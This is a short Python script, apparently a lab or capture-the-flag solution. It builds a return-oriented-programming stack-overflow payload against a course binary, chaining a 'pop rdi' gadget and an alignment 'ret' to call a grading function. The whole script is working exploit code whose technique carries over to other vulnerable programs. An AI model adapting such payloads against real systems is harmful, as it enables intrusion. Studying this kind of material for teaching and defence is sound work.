#!/usr/bin/env python3
"""Task 3: Return-Oriented Programming on dark-calc-nx (NX stack, ASLR).

The binary is non-PIE, so .text addresses are fixed. Inside
__libc_csu_init the trailing byte of `pop r15` (0x5f) followed by the
function's `ret` (0xc3) gives a `pop rdi; ret` gadget at 0x401a33.
A bare `ret` (0x401a34) is inserted first to keep the stack 16-byte
aligned for printf inside grade_eval.
"""
import struct
import sys

q = lambda x: struct.pack("<Q", x)

payload = b"A" * 0x18
payload += q(0x401a33)   # pop rdi ; ret
payload += q(4)          # grade argument -> rdi
payload += q(0x401a34)   # ret (stack alignment padding)
payload += q(0x401978)   # grade_eval

sys.stdout.buffer.write(payload)
